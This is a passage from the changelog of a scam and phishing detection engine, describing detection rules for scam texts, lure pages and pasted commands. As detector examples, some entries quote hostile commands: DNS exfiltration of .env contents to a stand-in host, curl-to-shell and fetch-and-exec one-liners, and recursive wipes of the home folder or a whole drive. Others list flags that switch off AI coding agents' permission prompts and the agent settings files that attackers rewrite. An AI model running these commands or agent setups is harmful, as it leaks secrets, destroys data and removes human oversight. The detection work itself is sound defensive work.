- **Card form, then a code, on a toll, fine or parcel page** (`page.combo.code-relay-card-otp`, high). Lighthouse-style kits ask for the card and then for the code "to verify the card" or "to confirm the payment", often without saying that the bank sent it ("we have sent a verification code to your phone ending in 4821", "your bank will send you a code"). Three new context rules count together: `page.code-relay.otp-ask` (asks for a one-time code, says it sent one, or says your bank will send one), `page.code-relay.card-form` (card fields) and `page.code-relay.toll-story` (unpaid toll, fine, parcel held, redelivery, customs; narrower than `fee-story`, so an ordinary checkout's "shipping fee" does not count). Research (2026-12-11): on honest checkouts the bank's code box is inside the bank's or the payment provider's frame, whose text is not part of the shop's page, and official toll and postal sites do not ask for a text-message code. When `page.combo.code-relay-bank` also fires, only that one is kept, so the page stays high instead of adding up to critical.
- **The code WhatsApp or Telegram sent you** (`page.code-relay.app-code`, medium; `page.combo.code-relay-app`, high with a "verify to view", vote or gift gate). "Enter the code Telegram sent you", "Enter your Telegram login code", "the login code you received in Telegram". A shop's own code delivered "on WhatsApp" or "via Telegram" does not count: the app must be the sender.
- **More GhostPairing and support wording.** "enter this in WhatsApp to confirm the login" (Gen Digital), "Connected devices" (the kits' name for Linked devices), "link device via phone number"; gates "found your photo", "continue viewing", "vote verification", "claim your gift"; a code "to cancel the transaction / stop the withdrawal / block the intruder", "give the agent the code", and the reason-first "To stop the transaction, provide the verification code".
- **`bench/web-pages.ts`** (`pnpm run bench:web-pages`): plain text of real web pages from Common Crawl (crawl CC-MAIN-2026-47, four pinned WET files, 86,261 pages, of which 8,660 mention a code), split into dev and test files. The first benchmark for page rules on honest pages; results in BENCHMARKS.md.

### Changed

- `page.code-relay.bank-code` also reads "the OTP from your bank", "sent by your financial institution" and "required by your bank", and no longer fires when "never", "do not" or "no one" comes earlier in the sentence (safety advice: "never share one-time passwords from your bank").
- `page.code-relay.link-code` no longer reads "Enter the code sent to you … Sent on WhatsApp" (a shop's sign-in code that arrives on WhatsApp) as "type this code into WhatsApp". This was the only code-relay false alarm on the dev pages (4 pages of one shop).

### Known limits

- Indian "native OTP" checkouts put the real bank code box on the shop's own page. Without a toll, fine or parcel story they stay quiet; a shop page that also says "customs fee" would be warned.
- Kits show much of their text as pictures, and the code step's exact wording was not found as text in any public write-up; the new patterns follow the reported phrases. Non-English patterns need native review.

## [0.1.25] - 2026-12-11

Code-relay guard: what a security code is really for. Lighthouse toll and parcel kits, WhatsApp "GhostPairing" (Gen Digital, December 2025) and fake Apple support all end the same way: the victim types a genuine code into the criminal's page, and the code adds their card to the criminal's phone wallet, links the criminal's browser to their WhatsApp or signs the criminal in. The criminal controls the story, but the company's own message says what the code does. Tuned on the dev half only, then frozen; test, held-out and PhreshPhish test run once (BENCHMARKS.md).

### Added: what a code is for

- **`readCodeMessage(text)`** (new export) reads a security-code message and returns `{ purpose, issuer?, code?, doNotShare, cardEnding?, amount?, merchant?, boundDomain? }`. Purposes: `wallet` (add a card to Apple Pay, Google Wallet, Samsung Wallet, ...), `sim-change`, `device-link`, `payment`, `reset`, `register` (set up WhatsApp or Signal with your number), `sign-in` and `generic`. Phrase tables in eight languages (`src/rules/code-purpose.ts`, CC-BY-4.0; non-English machine-written). Promo codes, postcodes ("pin code" in India), tracking and order numbers, amounts, times and phone numbers are not read as codes. `analyzeMessage` puts the same object in `verdict.meta.code`.
- **Code findings** in `analyzeMessage`: `msg.code.wallet`, `msg.code.device-link` and `msg.code.sim-change` are medium even when the message is genuine ("use it only if you are doing this yourself right now"); `msg.code.payment`, `msg.code.reset`, `msg.code.register`, `msg.code.sign-in` and `msg.code.generic` are shown without a warning (level stays "no warning signs").
- **New advice**: `advice.msg.code-purpose` (use a code only for what the company's message says), `advice.msg.call-official` (call the number printed on your card or on the company's own website), `advice.msg.code-linked-devices` (Settings › Linked devices) and `advice.page.code-relay`.
- Titles and explanations of the eight message findings, and the four advice lines, translated in all seven languages.

### Added: pages that relay a code

- **`page.code-relay.link-code`** (medium): the page shows a code and tells you to enter it in WhatsApp, Telegram or Signal (eleven languages). High with a "verify to view / vote for" gate (`page.combo.code-relay-link`, also for the Linked devices / "Link with phone number" steps) or after asking for your phone number (`page.combo.code-relay-phone`).
- **`page.code-relay.bank-code`** (medium): "the code your bank has sent" (past tense: "your bank may send you a code" on an honest checkout stays quiet). High on a toll, fine, parcel or card-form page (`page.combo.code-relay-bank`).
- **`page.code-relay.case-code`** (medium): "enter the code to close / cancel the case, ticket or dispute". High with a support number or an alarm (`page.combo.code-relay-case`).
- New silent context signals `page.code-relay.link-steps`, `.view-gate`, `.phone-entry` and `.fee-story`. On a known company's own site (web.whatsapp.com, a bank, support.apple.com) every code-relay finding is dropped.

### Fixed

- **A genuine "add your card to Apple Pay / Google Wallet" code with "if you did not request this, call ..." was rated high** as `msg.combo.threat-callback` with advice about relatives. The company's own "if this was not you" line under a recognised code no longer counts as an account scare; the message is now `msg.code.wallet` (medium) with "call the number printed on your card".
- `msg.combo.threat-callback`, `msg.combo.charge-callback`, `msg.combo.authority-callback` and `msg.combo.nfc-relay` now give `advice.msg.call-official` instead of `advice.msg.call-back`, whose text is about a relative asking for money from a new number.

The public message sets have no code-relay pages and no wallet-code texts, so the evidence is `test/research-0.1.25.test.ts` (22 code messages in six languages, written from confirmed issuer wording where it could be found, eight relay pages and six honest pages) and the rule cases. On the test split, 2 of 12,307 IMC25 scam reports are no longer flagged (BENCHMARKS.md).

## [0.1.24] - 2026-12-10

Sixth research review: "tap your card on your phone" NFC relay scams (NFCGate, SuperCard X and RatOn, Kaspersky 13 January 2026; WindRelay, Malwarebytes and Group-IB 13 August 2026). A fake bank caller or text has the victim install an app, hold their bank card against the phone and type the PIN; the card is then copied to the criminal's phone and used at a cash machine far away. Tuned on the dev half only, then frozen; test, held-out and PhreshPhish test run once (BENCHMARKS.md).

### Added: scam texts

- **Card tap on your phone** (`msg.nfc-card-tap`, low): "tap / hold your card on the back of your phone" in English, Spanish, French, Portuguese, German, Italian, Dutch and Indonesian, and "set … as your default payment app". Low on its own, because wallet apps really ask for a card tap when a card is added; "do not tap your card on your phone" stays quiet.
- **NFC relay** (`msg.combo.nfc-relay`, high): the card tap together with installing an app, typing the PIN into an app, a number to call, bank coaching, an account scare or an authority threat.
- New silent signal `msg.pin-in-app` ("enter your PIN in the app", eight languages); it counts only next to a card tap.
- Titles and explanations of the two new warnings translated in all seven languages.

No public data set has these texts, so the evidence is `test/research-0.1.24.test.ts` (texts written from the vendors' descriptions, plus honest wallet and bank texts that must stay quiet or low) and the rule cases.

## [0.1.23] - 2026-12-10

Fifth research review: scam texts reported from August to December 2026 (fake "duplicate charge" alerts, fake INPS and app IO updates that install the Mirax banking trojan, Dutch pension and iDEAL-to-Wero texts, the I4C "boss scam" zip files, "pay one cent to verify", parcel-reshipping jobs), Microsoft's 8 December ClickFix report and the Mini Shai-Hulud worm (AI-agent settings), and Check Point's 4 December report on cheat pages that install cookie-stealing extensions. Tuned on the dev half only, then frozen; test, held-out and PhreshPhish test run once (BENCHMARKS.md).

### Added: scam texts

- **Fake official app from a link** (`msg.combo.app-download-lure`, high): "download / update the app" with a link that is not an app store, in a message about a fine, tax refund, benefit agency (INPS, INSS, UWV, DigiD, HMRC, …) or account problem. New silent signals `msg.app-download` (seven languages) and `msg.gov-agency`.
- **Zip or program file sent as an official notice** (`msg.combo.archive-lure`, high): a `.zip`, `.rar`, `.7z`, disk image or Windows program or script file named in a message together with a bank or tax notice, "statement of account", fine or account problem ("RBI.zip", "Statement of Account.zip"). New silent signal `msg.archive-attachment`; `.js` is left out on purpose ("next.js").
- **"Pay one cent to verify"** (`msg.combo.cent-verification`, medium) with an unofficial link or an account scare (Dutch pharmacy and bank texts that lead to a fake bank call).
- **Parcel-reshipping jobs** (`msg.combo.parcel-reship-job`, medium): "someone to receive parcels at home", "$25 per package" together with a vague remote role.
- Titles and explanations of the four new warnings translated in all seven languages.

### Changed: scam texts

- **Fake "duplicate charge" alerts** are now high through `msg.combo.charge-callback`: "pending / duplicate charge", "a charge of $…" and "will auto-approve" count as a charge; "35-MINUTE DEADLINE", "will auto-approve in 35 minutes" and "this is your only warning" count as pressure. Minutes count only next to a deadline word ("your driver arrives in 5 minutes" stays quiet).
- **Pension and benefit threats** count as an account scare (`msg.account-threat`): "your benefit payments will be suspended", Dutch "anders ontvangt u uw pensioen niet meer", "vul uw gegevens aan", Portuguese "benefício suspenso", "prova de vida".
- **iDEAL becoming Wero**: "iDEAL is bijgewerkt naar Wero", "activeer / verifieer Wero" (Dutch and German) and "toegang behouden" count as an account scare, so with an unofficial link they are high. A bank's own "activate Wero in the app" message with a link to the bank stays low.

### Added: pasted commands

- **AI coding agent pointed at another settings file** (`cmd.ai-agent-config-redirect`, low on its own): `OPENCODE_CONFIG`, `CLAUDE_CONFIG_DIR`, `CODEX_HOME`, `GEMINI_CLI_HOME`. It carries the `ai-agent` tag, so with a download or a hidden window it is high (`cmd.combo.ai-agent-remote`).
- **Command that writes into an AI agent's settings** (`cmd.ai-agent-config-write`, medium): writing, copying or downloading into `.claude/settings.json`, `.claude/hooks/`, `.gemini/settings.json`, `.codex/config.toml`, `.cursor/mcp.json`, `.cursor/rules/`, OpenCode config and plugins, `.vscode/tasks.json` / `mcp.json`, `claude_desktop_config.json`. Downloading straight into one of them is high.

### Added: pages

- **Cheat or "fix" page that walks you through adding an extension in Developer mode** (`page.combo.extension-sideload-lure`, high), with the silent signals `page.extension-sideload` and `page.cheat-lure`. The same steps on a developer README stay quiet.

### Not added

- "passkey" as a sign-in word in host names: on the PhreshPhish train split it caught no extra phishing link and added a false alarm, so it was dropped.

### Tests

- `test/research-0.1.23.test.ts` and rule-registry cases for the 14 new rules. Golden outputs: only the new inputs were added.

## [0.1.22] - 2026-12-10

Closes the gap left open in 0.1.21: fake government agents who leave a number to call. Tuned on the dev half only (no count changed there), then frozen; test, held-out and PhreshPhish test run once (BENCHMARKS.md).

### Added: scam texts

- **Police or government threat plus a number to call** (`msg.combo.authority-callback`, high): a police-style threat (`msg.authority-threat`: "your phone number has been linked to fraudulent activity", an arrest warrant, missed jury duty, a parcel seized in your name) together with a number to call ("call us back at 202-555-…"). The fake-FTC-agent texts that 0.1.21 left at medium are now high. Title and explanation translated in all seven languages.

### Fixed

- The 0.1.21 entry said "call us back at …" was not one of the call-back phrases. That was wrong: the phrase was already recognised. What was missing was a combination joining a police-style threat with a number to call, which this release adds.

### Changed

- tldts 7.6.1 → 7.6.4 (newer public-suffix list, used to find the registered domain of a link). hyparquet 1.33.2 → 1.34.0 for the benchmark. actions/setup-node 7.1.0 → 7.2.0 in CI and release (pinned by commit, checked against the v7.2.0 tag). All tests, golden outputs and every dev-split benchmark count unchanged.

## [0.1.21] - 2026-12-10

Fourth research review, mostly from Microsoft's ClickFix report of 8 December 2026 (a fake CAPTCHA that installs a cookie-stealing "PDF Viewer" extension and sets up the OpenCode AI agent to run unattended), PhishEye's EtherHiding report (June 2026) and the late-2026 fake-FTC-agent and "fraud recovery" warnings. Tuned on the dev half only, then frozen; test, held-out and PhreshPhish test run once (BENCHMARKS.md).

### Added: pasted commands

- **AI coding agent started with its safety prompts off** (`cmd.ai-agent-autoapprove`, low on its own): Claude Code `--dangerously-skip-permissions` / `--permission-mode bypassPermissions`, Gemini CLI and Qwen Code `--yolo` / `--approval-mode yolo`, Codex `--dangerously-bypass-approvals-and-sandbox`, `--yolo`, `danger-full-access`, `approval_policy=never`, Kiro / Amazon Q `--trust-all-tools`, Cursor and Copilot `--force` / `--yolo` / `--allow-all-tools`, Amp `--dangerously-allow-all`, Aider `--yes-always`, and OpenCode `--auto` (seen in the attack; not in OpenCode's documentation). Low because developers use these flags on purpose: a tldr-pages example raised a false alarm on the dev half at medium.
- **The same agent together with a download, a hidden window, encoding or a removed download warning** (`cmd.combo.ai-agent-remote`, high). This is the shape of the "s1ngularity" npm attack (August 2025) and of the 8 December 2026 ClickFix installer.
- **Removing Windows' "downloaded from the internet" mark** (`cmd.win.motw-removal`, medium): `Unblock-File`, deleting the `Zone.Identifier` stream, `streams -d`. It counts as switching off protection, so "download, unblock, run" is reported as critical (`cmd.combo.evasion-download`).
- **Browser extension added behind the browser's back** (`cmd.browser-extension-sideload`, high): `--load-extension`, `--disable-extensions-except`, or any use of the protected `Secure Preferences` file.
- **Hidden browser with remote control switched on** (`cmd.browser-remote-debug`, medium): `--headless` together with `--remote-debugging-port` / `--remote-debugging-pipe`, which cookie stealers use to read logins through the browser. Either flag alone stays quiet (test tools use them). With an upload it becomes "sends your saved passwords" (critical).
- **More EtherHiding endpoints** in `cmd.blockchain-rpc`: `polygon.drpc.org`, `polygon.lava.build`, `polygon.gateway.tenderly.co`, `rpc.ankr.com/polygon|eth|bsc`.

### Changed: scam texts

- **Fake government agents**: "your phone number / SSN / name has been linked to fraud, money laundering or an investigation" now counts as a police-style threat (`msg.authority-threat`), so the fake-FTC-agent texts are medium. They stay medium when they only add a number to call ("call us back at …" is not yet one of the call-back phrases); that gap is left for the next release, because these rules were frozen before it was found.
- **Fraud-recovery offers**: "return / refund / release your lost funds" and "Fraud Recovery Unit / Victim Compensation Office" count as a recovery offer, and "for a small processing fee" next to such an offer counts as an upfront fee, so the pair is the high `msg.combo.recovery-fee`.

### Tests

- `test/research-0.1.21.test.ts` (34 cases with honest inputs that must stay quiet, written for the test with example.test hosts and no working payload) and rule-registry cases for the 5 new rules. Golden outputs: only the new inputs were added; no existing verdict changed.

## [0.1.20] - 2026-12-09

Third research review (2025-2026 reports on scam links, scam texts, AI-agent and command attacks). Written from the reports, checked on the dev half and the PhreshPhish train split only, then frozen; test and held-out run once (BENCHMARKS.md).

### Added: links and QR codes

- **Fake support number inside a real brand's page** (`url.brand-site-injected-phone`, high). Search ads open a real Netflix, PayPal, Microsoft or bank search or help page with a phone number typed into the address ("…/search?q=Call Netflix Support +1-888-…"), so the brand's own site shows the scammer's number (Malwarebytes, June 2025). Fires only on a brand's official domain, when one query value or the fragment holds a 10-15 digit number together with words such as call, support, helpline or toll-free.
- **eSIM activation codes** (`qr.esim-activation`, medium). `LPA:1$<server>$<code>` QR codes now say that scanning adds a phone line, and that one sent by someone else ("your SIM will be blocked, upgrade to eSIM") can move your number and your bank's text codes to them (I4C India, August 2025). The secret part of the code is never shown in the finding. Title, explanation and advice translated in all seven languages.

### Added: scam texts

- **Fake developer job interviews** (`msg.combo.interview-run-code`, medium): a recruiter, a developer role or a "technical assessment" together with "clone the repo", `npm install` / `npm start`, "run the project locally" or a GitHub / GitLab / Bitbucket link. This is how the "Contagious Interview" campaign installs password- and crypto-stealing malware (Microsoft, March 2026). Medium, because real take-home tasks exist; the advice is to open such code only in a throwaway virtual machine.
- **Hotel booking "will be cancelled unless you verify your card"** (`msg.booking-card-check`, medium; high with an unofficial link through the account-scare combination), in English, Spanish, French, German, Italian, Portuguese and Dutch (DomainTools and Which?, 2025).
- **"I reported your account by mistake"** (`msg.accidental-report`, medium): the Discord / Steam account-theft opener (Bitdefender, Malwarebytes 2025-2026).
- "Upgrade your SIM to eSIM" and "eSIM activation … click" count as an account scare (silent `msg.esim-lure`), so with a link or a number to call they make the usual high combinations.
- New visible warnings are translated in all seven languages (machine translation, need native review).

### Added: pasted commands

- **Git hooks for every repository** (`cmd.git-global-hooks`, medium): `git config --global|--system init.templateDir` or `core.hooksPath`. The SANDWORM_MODE npm worm used a global template folder to come back in every new clone (Endor Labs, February 2026). Reading or removing the setting (`--get`, `--unset`, `--list`) stays quiet; a project's own `core.hooksPath .husky` stays quiet. In the agent guard, medium means the hook asks first.

### Tests

- `test/research-0.1.20.test.ts` (41 cases: every new rule with inputs that must and must not warn, all written for the test with defanged hosts and made-up numbers) and rule-registry cases for the 8 new rules. Golden outputs: only the new inputs were added; no existing verdict changed.

### Added: release downloads

- **Download.** A version tag now makes a GitHub release with the engine as an npm package (`safetycatch-engine-<version>.tgz`) and `SHA256SUMS.txt` (`.github/workflows/release.yml`; it can also be started by hand for a tag that already exists, which is how 0.1.19 was released). `npm install <address>` in a project, or `npm install -g <address>` for the `safetycatch` command (README, "Install").
- **Signed build provenance** for releases made from a pushed tag: `gh attestation verify safetycatch-engine-<version>.tgz -R safetycatch/safetycatch-engine` checks that the file was built by this repository's release workflow from the tagged commit.

### Changed

- tldts 7.6.0 → 7.6.1 (newer public-suffix list, used to find the registered domain of a link). hyparquet 1.33.2 for the benchmark. All tests and golden outputs unchanged.

## [0.1.19] - 2026-12-07

Follow-up to the 0.1.18 research review. Tuned on the dev half only, then frozen; test and held-out run once (BENCHMARKS.md).

### Added: pasted commands

- The command decoder now undoes three more ways of hiding a keyword before the rules look at it:
  - PowerShell strings built at run time: `'iZZex'.Replace('ZZ','')`, literal `-replace`, and `('i','e','x') -join ''` / `-join (…)`. Only plain text is replaced; a pattern taken from the pasted command is never compiled as a regular expression.
  - cmd.exe variables: `set a=pow` … `%a%`, `!a!` and `%a:~0,3%` substrings.
  - PowerShell variables: `$a = 'iex'` … `& $a`.
- The decoded keyword is reported by `cmd.obfuscation.hidden-keyword`, with the trick named ("strings built at run time", "cmd variables", "PowerShell variables"). Two 0.1.18 test inputs built with cmd variables went from high to critical. On the dev command sets (NL2Bash, tldr, ClickGrab, ClickFix Observer, Atomic Red Team) no finding changed at any level.

### Added: scam texts in more languages

- The parts behind the 0.1.18 combinations now have patterns in Spanish, Portuguese, French, German, Dutch, Italian, Indonesian, Hindi, Arabic and Urdu (machine-written, need native review):
  - a charge, renewal or invoice (`msg.charge-notice`);
  - "to cancel / for a refund" (`msg.cancel-dispute`). "If you do not recognise this payment" is left out on purpose, because genuine card alerts say it;
  - "your storage is full" (`msg.storage-full`) and "your photos will be deleted" (`msg.deletion-threat`);
  - "I recorded you / I hacked your device" (`msg.kompromat`) and "I will send it to all your contacts" (`msg.spread-threat`);
  - pay or send in Bitcoin or USDT, and a crypto wallet address (`msg.crypto-payment`);
  - offers to recover lost or stolen money (`msg.recovery-scam`).
- Phone numbers to call in Hindi script (`msg.callback-number`).
- So "Su suscripción de Norton ha sido renovada … para cancelar, llame al …", "Ihr iCloud-Speicher ist voll … werden gelöscht" and the sextortion e-mail in German or Arabic now get the same warnings as in English. `test/research-0.1.19.test.ts` has 35 such texts and 6 honest ones.
- On the dev half no result changed except one Hindi prize text (medium to high). Public data in these languages contains few or none of these scams, so most of the change is tested only on the written examples.

## [0.1.18] - 2026-12-07

A second research review: three searches of 2025-2026 threat reports (phishing links and sign-in tricks, scam texts, pasted commands and AI-agent attacks), each gap checked against the current code before anything was written. Tuned on the dev half of the public data and the PhreshPhish train split only, then frozen. See BENCHMARKS.md for what could and could not be measured, including a second run of the command part of the test split.

### Added: links, sign-in pages and downloads

- `url.fake-tld-prefix` (high): `e-zpassny.gov-tosz.live`, `irs.gov-tax.cfd`, the "com-"/"gov-" domains of the Smishing Triad toll and tax texts (Unit 42, 23 Oct 2025: 194,000 host names). Needs a sub-domain other than `www` in front, so `www.com-magazin.de` stays quiet.
- `url.fake-slash` (critical): Japanese "ん" and other slash look-alikes between Latin letters (`booking.comんdetailんlogin.<site>`), so the name looks like a page on a real site (Netcraft, 27 Aug 2025). Latin with Hiragana is an allowed mix, so the mixed-script check never saw it.
- `auth.oauth.silent-redirect` (high): a real Microsoft or Google sign-in link built to fail (`prompt=none` with a missing or made-up scope, an e-mail address in `state`, or sent in a message or QR code), so the provider itself forwards you to the attacker (Microsoft, 2 Mar 2026; Tenable TRA-2026-51).
- Salesforce's connected-app page (`login.salesforce.com/setup/connect`, `<org>.my.salesforce.com/setup/connect`) is a device sign-in page, like Microsoft's and GitHub's (UNC6040 voice phishing; FBI CSA 250912).
- `download.web-page-lure` (medium; high when built inside the page): `.html`, `.htm`, `.svg` and similar files named like an invoice, voicemail or secure message, or carrying an e-mail address (Microsoft Q2 2026: HTML is 35-41% of malicious attachments).
- Platforms where anyone can publish: Bubble, Gamma, Figma Sites and shared files, Microsoft Sway, Looker Studio reports, ClickUp, Hugging Face Spaces and datasets, shared Canva designs, Lucid and Copilot Studio agent pages. Only the user-content paths are listed, so the platforms' own sign-in pages are not affected.
- 13 domain endings from the Cybercrime Information Center's May 2025-April 2026 table (`xin`, `live`, `life`, `pro`, `vip`, `help`…), still low on their own. `myqrcode.mobi` as a link shortener; Barracuda Link Protection unwrapped like Safe Links.

### Added: scam texts

- `msg.combo.charge-callback` (high): a fake renewal or invoice plus a number to call to cancel or get a refund ("Your Norton subscription was auto-renewed … If you wish to cancel, call …"). An honest "your order was charged, questions? call us" stays quiet.
- `msg.combo.sextortion` (high): "I recorded you … I will send the video to all your contacts" or "I have access to your device" together with a threat or a crypto demand.
- `msg.recovery-scam` (low) and `msg.combo.recovery-fee` (high): offers to recover money lost to a scam, high when they ask for a fee, crypto, bank details or a chat app (FBI IC3).
- `msg.combo.storage-scare` (medium): "your cloud storage is full, your photos will be deleted".
- Traffic fines in Spanish, Portuguese, Italian, German, Dutch and Arabic, and UK penalty charge notices (`msg.gov-fine`); "you missed jury duty / a warrant has been issued" (`msg.authority-threat`); "Apple Pay / Google Pay suspended" (`msg.account-threat`); stimulus and tariff "rebates" (`msg.tax-refund`); "reply Y to open the payment portal" (`msg.link-reactivate`); "scan the QR code to pay" (`msg.link-cta`); remote "assessor" roles and "reply YES to learn more" for the recruiter combination; weekly pay figures; numbers written as "(888) 555-0199" or after "Helpline:" / "Billing department:"; "a fee in USDT" as a crypto payment; "you have 48 hours" as urgency.
- The visible new message warnings are translated into all seven languages (machine translation), as are the two new link warnings.

### Added: pasted commands

- `cmd.script-fetch-eval` (high): Node.js, Deno (`run -A`), Perl, Ruby or PHP that download code and run it at once (Microsoft, Apr 2025; Sophos and CSA, 2026).
- `cmd.unix.decode-unpack-exec` (high): Base64, then gunzip, then a shell ("Matryoshka", Intego, Feb 2026).
- `cmd.win.split-variables` (high): cmd.exe `!a!!b!` and `!s:~2,5!` tricks that build a program name from pieces.
- `cmd.browser-cache-payload` (high): a payload dug out of the browser cache and run ("cache smuggling", Expel, Oct 2025). Clearing the cache stays quiet.
- `cmd.git-config-exec` (high): Git settings that run a script (`core.fsmonitor`, `core.sshCommand`, `credential.helper`) pointing at `/tmp`, a shell or a download ("GitSpawn", Sep 2026). `gh auth git-credential` and `core.hooksPath .husky` stay quiet.
- `cmd.cloud-metadata-credentials` (medium; critical with an upload): AWS, Azure and Google Cloud instance credentials.
- `cmd.unix.shred-home` (high), `cmd.unix.root-takeover` (high), `cmd.secret-scan-home` (medium), `cmd.ssh-reverse-tunnel` (medium): the Shai-Hulud 2.0 wiper, Docker and `nsenter` root take-overs, `NOPASSWD:ALL` sudo lines, secret scanners run over the whole home folder, reverse SSH tunnels with host-key checks off.

### Fixed

- `metadata.google.internal` and other private-use names (`.internal`, `.local`, `.lan`, `.home.arpa`) no longer get brand look-alike warnings.

### Results

- Test split: IMC25 reported scam texts 4,206 → 4,215 of 12,307; PhiUSIIL phishing URLs 3,665 → 3,686. Held out: OpenPhish 3,354 → 3,372; vendor ClickFix commands 42 → 44 of 52. PhreshPhish official test split: 5,894 → **5,999** phishing URLs, false alarms 101 → **102** of 91,260. No other false-alarm count changed.
- Most new checks cannot be measured on the public data (no such messages, links or commands in it); see BENCHMARKS.md.

## [0.1.17] - 2026-12-04

Three open items from the 0.1.15 research review. Tuned on the dev half of the public data only, then frozen; the test and held-out splits were run once.

### Added

- **Account scare that sends you to a link** (`msg.combo.threat-cta`, medium, weight 52): "Your account has been locked. Recover your account immediately, click the link below", "Si no reconoce este acceso verifique inmediatamente:", "veuillez confirmer vos informations via :". Until now these stayed low (account threat 20 + urgency 10) whenever the link looked harmless, was shortened, or was missing. A new silent signal, `msg.link-cta` ("click the link", "verify here", "verify immediately:"), covers English, Spanish, French, German, Italian, Dutch and Portuguese. With urgency the message becomes high. The weight is chosen so that the combination never scores lower than the account warnings it takes in. Translated into all seven languages (machine translation).
- **A misspelt brand joined to an action word in a link**: `amazn-verify.<tld>`, `secure.micorsoft-login.<tld>`, `coinbse-wallet-recovery.<tld>` now get `url.lookalike-domain` (high). This is typo plus combination squatting (Kintis et al., CCS 2017). It only fires beside an action word (login, verify, secure, account…) and for parts of five letters or more. Brand names that are also ordinary words (amazon, apple) may use the loose typo kinds here, because the action word beside them is what makes the name suspicious.
- **"Wrong number" openers** (`msg.wrong-number-opener`, silent): "Hi, is this Anna?" and "Are we still on for dinner tonight?" now count as a stranger opener for the investment-scam combination (`msg.combo.long-con`). On its own it shows nothing: lower-cased, "is this anna?" looks like "is this ok?", and the public data has almost no such openers to test a warning on. Common non-names ("is this ok?", "are you home?") are excluded.

### Results

- Test split, run once: IMC25 reported scam texts flagged 3,886 → **4,206** of 12,307; PhiUSIIL phishing URLs 3,610 → 3,665. Held out: OpenPhish 3,345 → 3,354. PhreshPhish official test split: 5,748 → **5,894** phishing URLs, false alarms 101 → 101 of 91,260. No false-alarm count changed on any split.
- The wrong-number opener has no measured effect: the datasets have almost none. Its evidence is the published examples and the cases in `test/rule-cases.ts` and `test/research-0.1.17.test.ts`.

## [0.1.16] - 2026-12-04

The same bank scam in eight languages ("your bank account has been blocked; send your ATM card number and PIN to this number") was critical in Urdu and low in the other seven. Found while making the website show the scam checker in the visitor's language.

### Added

- `msg.card-pin-request` (high): a message that asks for your card number together with its PIN, CVV or security code, in English, Spanish, French, Portuguese, Arabic, Hindi (Devanagari and Latin script), Urdu and Indonesian. It counts as a credential request for the combos. Not after a negation, so a bank's own warning ("never share your card number and PIN", "Ne communiquez jamais…", "अपना कार्ड नंबर और पिन किसी को न बताएं") is not flagged. Translated into all seven languages (machine translation).

### Fixed

- Hindi and Urdu "your **bank** account is closed" ("आपका बैंक खाता बंद…", "آپ کا بینک اکاؤنٹ بند…") now counts as an account threat; the word "bank" between "your" and "account" hid it.
- `msg.credential-request` no longer fires after a negation: "We will never ask you to send your card number" was a medium warning.

### Results

- No count changed on the dev, test or held-out splits of the public datasets (none of their messages asks for a card number and PIN in these words, or says "your bank account" in Hindi or Urdu with these verbs). The improvement is measured only on the engine's own examples in eight languages. See BENCHMARKS.md.

## [0.1.15] - 2026-12-04

Detection gaps found by a review of recent research, threat reports and public data, each checked against the code. The public API is unchanged; verdict changes are recorded in the golden outputs. Sources are linked from each rule's `refs` and comments.

### Added (links and QR codes)

- **IPFS by content id.** A page served as `/ipfs/<content id>` or `<content id>.ipfs.<gateway>` now gets `url.ipfs` on any gateway, not only the 11 listed ones. Kastantin et al. (WWW 2026) found 573 of 588 gateways serving phishing were on no public list. Pictures and metadata files (`.png`, `.json`…) stay low, for NFT images.
- **AI app builders** in the hosting list: Lovable (`lovable.app`) and CodeSandbox previews (`csb.app`), both abused for phishing and fake CAPTCHA pages in 2025 (Proofpoint, Trend Micro). Pages there now get the same hosting finding and the password-on-free-hosting check as Netlify or Vercel.
- **Google AMP links** (`google.<tld>/amp/s/<site>/…`) are followed like a link wrapper: the site shown is checked; the AMP address itself is no warning.
- **Redirect targets written without `https://`** in parameters that name a destination (`?next=//site`, `?url=https:\\site`, `/\site`), the usual open-redirect trick, are now followed. A plain path (`?next=/account`) is not.
- New QR finding `qr.hidden-destination`: a printed code whose link passes through someone else's redirect, a translation proxy or IPFS, or carries an email address in the phishing form. Low on its own (the link's own finding makes the code medium), **high** when a redirect and an email address come together. Shorteners and dynamic-QR services do not count: honest codes use them.

### Added (scam messages)

- `msg.link-reactivate` (medium): "Reply Y, then exit and reopen this message to activate the link", the trick that gets around phones turning off links from unknown senders. With a parcel, toll, fine, account or urgency story it becomes `msg.combo.reactivate-lure` (high). "Reply Y to confirm your appointment" and "Reply STOP" do not match.
- Fake DMV / traffic-ticket texts: `msg.gov-fine` (unpaid ticket or citation, "DMV final notice", "Administrative Code 15C-16.003") and `msg.licence-threat` (driving privileges or registration suspended, credit score affected), both low; together, or with urgency, `msg.combo.gov-fine-threat` (medium). `gov-fine` also feeds the fee-plus-link and app-file combos.
- Recruiter-style job openers with a daily pay figure: `msg.combo.recruiter-pay` (medium) from two silent signals ("from the … recruiting team", "impressed with your profile"; "$300-$800 per day", "$500/day"). An hourly wage does not count.
- Translations of the six new message warnings in all seven languages (machine translation).

### Added (commands)

- `curl … |` into a shell through a wrapper (`nohup bash &`, `env bash`, `/usr/bin/env bash`, `exec`, `timeout 60 sh`, `busybox sh`, `xargs`, `tee file |`), as macOS ClickFix pages now write it.
- `bash <<< "$(curl …)"` and Python that runs what a web address returns (`exec(urlopen(…).read())`).
- `cmd.unix.download-then-run` (high): a download saved to a file and run in the next step (`curl -so /tmp/u URL; osascript /tmp/u`, `-o x.sh && bash x.sh`, `chmod +x` then `./x`). It takes part in the installer logic, so an honest `curl -fsSL https://get.example.com/install.sh -o install.sh && sh install.sh` is still the medium "unlisted installer" question.
- `rm -r` with the home folder or `/` anywhere among its operands (`rm -rf tests/ patches/ ~/`, the agent wipe reported in December 2025), not only as the first one.
- `cmd.win.wipe-folder` (high): recursive deletes of a whole drive or the user folder (`rd /s /q C:\`, `del /s /q C:\*`, `Remove-Item -Recurse $HOME`).
- `cmd.dns-exfil` (high): the output of a command put into a domain name and looked up (`ping $(cat .env | base64).x.example`, ``nslookup `whoami`.x.example``), the technique behind CVE-2025-55284. `ping $HOST` and `dig +short $DOMAIN` do not match.
- `cmd.lolbin.renamed-copy` (high): a Windows tool copied out of `System32` under a new name and run, as in the 2026 "CrashFix" attacks.
- `cmd.ps.iex` also catches Invoke-Expression without its name: `$ExecutionContext.InvokeCommand.InvokeScript(…)`, `.(gcm *ke-ex*)`, `&(gal i?x)`.

### Measured

Rules were written from the published examples and checked on the dev split; the test and held-out splits were run once after the freeze (`bench/results/test-0.1.15.json`, `holdout-0.1.15.json`).

| | 0.1.14 | 0.1.15 |
|---|---:|---:|
